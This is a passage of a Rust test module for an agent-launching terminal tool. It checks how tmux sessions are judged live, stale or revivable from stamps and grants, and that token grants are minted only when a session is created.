        fn a_stamp_this_run_made_is_live_while_its_grant_is_held() {
            let held = plan(true, &mark(NONCE, Some(GRANT)), Some(&runtime()), &|g| g == GRANT, &|_| panic!("probe?"));
            assert!(held.exists && held.verdict == Reattach::Live);
            assert_eq!(held.own_grant.as_deref(), Some(GRANT), "what to adopt");
            let gone = plan(true, &mark(NONCE, Some(GRANT)), Some(&runtime()), &|_| false, &|_| panic!("probe?"));
            assert_eq!(gone.verdict, Reattach::Stale);
            assert!(gone.own_grant.is_none());
        }

        #[test]
        fn another_listeners_stamp_is_live_only_when_it_confirms() {
            let stamp = mark(OTHER, Some(GRANT));
            let yes = plan(true, &stamp, Some(&runtime()), &|_| panic!("held?"), &|m| m.port == 4001);
            assert_eq!(yes.verdict, Reattach::Live);
            assert!(yes.own_grant.is_none(), "nothing of another process's store is adopted");
            let no = plan(true, &stamp, Some(&runtime()), &|_| panic!("held?"), &|_| false);
            assert_eq!(no.verdict, Reattach::Stale);
        }

        #[test]
        fn a_session_with_no_stamp_or_no_grant() {
            assert_eq!(plan(true, &Stamp::Unmarked, Some(&runtime()), &|_| false, &|_| false).verdict, Reattach::Stale);
            assert_eq!(plan(true, &mark(OTHER, None), Some(&runtime()), &|_| false, &|_| false).verdict, Reattach::NoGrant);
        }

        /// R1: after a revival the stamp may still carry the previous run's
        /// nonce on this listener's own port. It is looked up in this store
        /// (never probed: that would ask this listener itself) and adopted —
        /// but only while the downtime cap still allows the previous run.
        #[test]
        fn a_previous_runs_stamp_on_the_own_port_is_looked_up_and_adopted_within_the_cap() {
            let own_port = Stamp::Marked(Mark { nonce: OTHER.into(), grant: Some(GRANT.into()), port: 4000 });
            let within = plan_for(true, &own_port, Some(&runtime()), &|g| g == GRANT, &|_| panic!("probe?"), &|n| n == OTHER, &|_| None);
            assert_eq!(within.verdict, Reattach::Live);
            assert_eq!(within.own_grant.as_deref(), Some(GRANT), "adopted, so its lanes follow the new PTY id");
            let past = plan_for(true, &own_port, Some(&runtime()), &|_| panic!("held?"), &|_| panic!("probe?"), &|_| false, &|_| None);
            assert_eq!(past.verdict, Reattach::Stale, "past the cap nothing of the previous run is adopted");
            assert!(past.own_grant.is_none());
        }

        /// A stale stamp whose row passes every guard is revived; any other
        /// verdict never asks the record.
        #[test]
        fn a_stale_session_is_revived_when_its_record_passes() {
            use crate::services::root_mcp::root_mcp_reattach::Row;
            let row = Row { grant: GRANT.into(), ..Row::default() };
            let revived = plan_for(true, &mark(OTHER, Some(GRANT)), Some(&runtime()), &|_| false, &|_| false, &|_| false, &|m| {
                (m.grant.as_deref() == Some(GRANT)).then(|| row.clone())
            });
            assert_eq!(revived.verdict, Reattach::Stale);
            assert_eq!(revived.revive, Some(row.clone()));
            let refused = plan_for(true, &mark(OTHER, Some(GRANT)), Some(&runtime()), &|_| false, &|_| false, &|_| false, &|_| None);
            assert!(refused.verdict == Reattach::Stale && refused.revive.is_none(), "the Phase 1 way");
            let never = |_: &Mark| -> Option<Row> { panic!("the record is asked only for a stale stamp") };
            for (stamp, held) in [(mark(NONCE, Some(GRANT)), true), (mark(OTHER, None), false)] {
                let plan = plan_for(true, &stamp, Some(&runtime()), &|_| held, &|_| false, &|_| false, &never);
                assert!(plan.revive.is_none());
            }
            assert!(plan_for(true, &Stamp::Unmarked, Some(&runtime()), &|_| false, &|_| false, &|_| false, &never).revive.is_none());
        }

        /// The AI switch lets a launch through only as a rejoin of a live
        /// session, and on tmux a rejoin is still a create-or-attach: that
        /// answer is the mux's own `has`, never the cached stamp listing, which
        /// may still name a session that ended a moment ago.
        #[test]
        fn a_rejoin_is_judged_live_not_from_the_cached_listing() {
            use crate::services::session_mux::{ClientCmd, Key, MuxError, MuxKind, PaneInfo, SessionInfo, SessionMarks, SessionMux};
            struct Ended;
            impl SessionMux for Ended {
                fn kind(&self) -> MuxKind { MuxKind::Tmux }
                fn available(&self) -> bool { true }
                fn wrap(&self, _opts: &mut PtyOptions) {}
                fn spawn_detached(&self, _opts: &PtyOptions) -> Result<(), MuxError> { Ok(()) }
                fn attach_client(&self, _name: &str, _for_phone: bool) -> Result<ClientCmd, MuxError> { Err(MuxError::NotFound) }
                fn list(&self) -> Result<Vec<SessionInfo>, MuxError> { Ok(Vec::new()) }
                // The cached listing still names it...
                fn mcp_marks(&self) -> Result<SessionMarks, MuxError> {
                    Ok(SessionMarks::from_rows([("s".to_string(), Some(format!("{NONCE}:-:1")))]))
                }
                // ...but it is gone.
                fn has(&self, _name: &str) -> Result<bool, MuxError> { Ok(false) }
                fn pane(&self, _name: &str) -> Result<PaneInfo, MuxError> { Err(MuxError::NotFound) }
                fn screen(&self, _name: &str) -> Result<String, MuxError> { Ok(String::new()) }
                fn scrollback(&self, _name: &str, _lines: usize) -> Result<Vec<u8>, MuxError> { Ok(Vec::new()) }
                fn send_keys(&self, _name: &str, _keys: &[Key]) -> Result<(), MuxError> { Ok(()) }
                fn paste(&self, _name: &str, _text: &str, _bracketed: bool) -> Result<(), MuxError> { Ok(()) }
                fn env_text(&self, _name: &str) -> Option<String> { None }
                fn kill(&self, _name: &str) -> Result<(), MuxError> { Ok(()) }
                fn rename(&self, _old: &str, _new: &str) -> Result<(), MuxError> { Ok(()) }
            }
            assert!(!local_session_live(&Ended, "s"), "a session that ended is no rejoin");
        }

        /// The other way round: the AI switch let a rejoin through on the
        /// live `has`, while the cached listing does not name the session yet.
        /// Classified from the cache it was a create, and the launch minted
        /// and recorded tokens that the attached agent never sees. The plan
        /// reads the listing again past the cache, and a rejoin it still
        /// cannot place mints nothing.
        #[test]
        fn an_ai_off_rejoin_is_planned_from_a_live_listing_and_never_mints() {
            use crate::services::session_mux::{ClientCmd, Key, MuxError, MuxKind, PaneInfo, SessionInfo, SessionMarks, SessionMux};
            /// Live but not in the cached listing; `fresh` is what a read
            /// past the cache answers.
            struct Behind {
                fresh: Option<String>,
            }
            impl SessionMux for Behind {
                fn kind(&self) -> MuxKind { MuxKind::Tmux }
                fn available(&self) -> bool { true }
                fn wrap(&self, _opts: &mut PtyOptions) {}
                fn spawn_detached(&self, _opts: &PtyOptions) -> Result<(), MuxError> { Ok(()) }
                fn attach_client(&self, _name: &str, _for_phone: bool) -> Result<ClientCmd, MuxError> { Err(MuxError::NotFound) }
                fn list(&self) -> Result<Vec<SessionInfo>, MuxError> { Ok(Vec::new()) }
                fn mcp_marks(&self) -> Result<SessionMarks, MuxError> { Ok(SessionMarks::default()) }
                fn fresh_mcp_marks(&self) -> Result<SessionMarks, MuxError> {
                    Ok(match &self.fresh {
                        Some(stamp) => SessionMarks::from_rows([("s".to_string(), Some(stamp.clone()))]),
                        None => SessionMarks::default(),
                    })
                }
                fn has(&self, _name: &str) -> Result<bool, MuxError> { Ok(true) }
                fn pane(&self, _name: &str) -> Result<PaneInfo, MuxError> { Err(MuxError::NotFound) }
                fn screen(&self, _name: &str) -> Result<String, MuxError> { Ok(String::new()) }
                fn scrollback(&self, _name: &str, _lines: usize) -> Result<Vec<u8>, MuxError> { Ok(Vec::new()) }
                fn send_keys(&self, _name: &str, _keys: &[Key]) -> Result<(), MuxError> { Ok(()) }
                fn paste(&self, _name: &str, _text: &str, _bracketed: bool) -> Result<(), MuxError> { Ok(()) }
                fn env_text(&self, _name: &str) -> Option<String> { None }
                fn kill(&self, _name: &str) -> Result<(), MuxError> { Ok(()) }
                fn rename(&self, _old: &str, _new: &str) -> Result<(), MuxError> { Ok(()) }
            }
            let rt = runtime();
            // This run stamped it, and the grant is no longer held: stale.
            let stamped = Behind { fresh: Some(format!("{NONCE}:{GRANT}:{}", rt.port)) };
            let rejoin = local_session_plan_in(&stamped, "s", Some(&rt), true);
            assert!(rejoin.exists, "the live listing names it");
            assert_eq!(rejoin.verdict, Reattach::Stale, "judged from its stamp, so the card is offered");
            // A launch that may create keeps the cached answer.
            assert_eq!(local_session_plan_in(&stamped, "s", Some(&rt), false).verdict, Reattach::Create);
            // Not even the fresh listing names it (it ended in between): an
            // attach-only launch still mints nothing.
            let gone = local_session_plan_in(&Behind { fresh: None }, "s", Some(&rt), true);
            assert_eq!(gone.verdict, Reattach::NoGrant, "no grant for an attach");
            assert!(!gone.stamps && gone.own_grant.is_none() && gone.revive.is_none());
            // A backend that cannot list stamps grants a create as before,
            // but never an attach.
            assert_eq!(attach_only(plan(true, &Stamp::Unknown, Some(&rt), &|_| false, &|_| false)).verdict, Reattach::NoGrant);
            let live = attach_only(plan(true, &mark(NONCE, Some(GRANT)), Some(&rt), &|g| g == GRANT, &|_| panic!("probe?")));
            assert_eq!(live.verdict, Reattach::Live, "any other verdict stands");
            // `prepare` plans the AI switch's rejoin as one.
            let source = include_str!("launch_prep.rs");
            let start = source.find("pub async fn prepare(").expect("prepare");
            let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
            let rejoin = body.find("host_attach_only = true;").expect("the AI switch's rejoin");
            let plan = body.find("local_session_plan(&opts, agent_spawn, remote_agent_run, host_attach_only)").expect("planned as a rejoin");
            assert!(rejoin < plan);
        }

        /// A backend that cannot read stamps keeps today's behaviour and writes
        /// none; so does a process with no listener.
        #[test]
        fn what_cannot_be_stamped_is_granted_as_before() {
            let unknown = plan(true, &Stamp::Unknown, Some(&runtime()), &|_| false, &|_| false);
            assert!(unknown.exists && unknown.verdict == Reattach::Create && !unknown.stamps);
            let none = plan(true, &mark(NONCE, Some(GRANT)), None, &|_| true, &|_| true);
            assert!(none.verdict == Reattach::Create && !none.stamps);
        }

        /// `prepare` reads the stamp before it grants, grants only on a create
        /// and never mints on a reattach; the grant stamps the new session.
        #[test]
        fn prepare_grants_only_on_a_create() {
            let source = include_str!("launch_prep.rs");
            let start = source.find("pub async fn prepare(").expect("prepare");
            let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
            let plan = body.find("local_session_plan(").expect("the stamp is read");
            let grant = body.find("root_mcp::grant_lanes(").expect("the grant");
            assert!(plan < grant, "the verdict comes first");
            assert_eq!(body.matches("root_mcp::grant_lanes(").count(), 1, "one grant site");
            let gate = body.find("if verdict == Reattach::Create || reviving {").expect("the grant is behind the verdict");
            assert!(gate < grant && grant - gate < 200, "grant_lanes is the first thing a create (or a revival) does");
            assert!(body.contains("tokens().adopt("), "a live reattach re-keys the held grant");
            assert!(body.contains("opts.mcp_mark = Some(mark);"), "a created session is stamped");
            assert!(body.contains("let mut mcp_stale = verdict == Reattach::Stale && !reviving;"), "a stale verdict reaches the launch");
            // A revival swaps after the fence stamped the push binding, keeps
            // nothing fresh in the session's environment, and decides the
            // stale flag from what came back.
            let fence = body.find("stamp_push_fence_scope(").expect("the push binding's fence scope");
            let revive = body.find("reattach::revive(").expect("the revival");
            assert!(fence < revive, "identities are compared once every binding is final");
            assert!(body.contains("mcp_stale = outcome.lost;"));
            let strip = body.find("if reviving {").expect("the fresh tokens are stripped");
            assert!(revive < strip && body[strip..].contains("opts.env.remove(*var);"));
            assert!(body.contains("reattach::stamp_grant(&opts.env)"), "a stamp names a revivable lane first");
        }

        /// R3 (finding 4): a revival only attaches. `prepare` makes a
        /// reviving launch attach-only, and on tmux an attach-only launch's
        /// argv is the attach client's, so a session that ended since the
        /// listing is never created again as a fresh agent without a token.
        #[test]
        fn a_revival_only_attaches() {
            let source = include_str!("launch_prep.rs");
            let start = source.find("pub async fn prepare(").expect("prepare");
            let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
            let reviving = body.find("let reviving = revive_row.is_some();").expect("the revival verdict");
            let attach_only = body.find("host_attach_only |= reviving;").expect("a revival is attach-only");
            assert!(reviving < attach_only);
            let wrap = body.find("mux.wrap(&mut opts);").expect("the tmux wrap");
            let swap = body.find("attach_only_client(&mut opts, mux.as_ref());").expect("the attach-only argv");
            assert!(wrap < swap, "the wrap's argv is what gets replaced");

            let mux = crate::services::session_mux::tmux::TmuxMux::isolated("r3-attach-only");
            let launch = || -> PtyOptions {
                serde_json::from_value(serde_json::json!({ "id": "p:a", "cmd": "tmux", "args": ["new-session", "-A", "-s", "s1", "claude"],
                    "cwd": "", "cols": 80, "rows": 24, "tmux_session": "s1" }))
                .unwrap()
            };
            let mut opts = launch();
            opts.mux_wrapped = true;
            attach_only_client(&mut opts, &mux);
            assert!(!opts.args.iter().any(|a| a == "new-session" || a == "-A"), "{:?}", opts.args);
            assert!(opts.args.ends_with(&["attach-session".to_string(), "-t".into(), "=s1".into()]), "{:?}", opts.args);
            // Not wrapped by a mux: nothing to swap.
            let mut plain = launch();
            attach_only_client(&mut plain, &mux);
            assert_eq!(plain.args[0], "new-session");
        }
    }
}
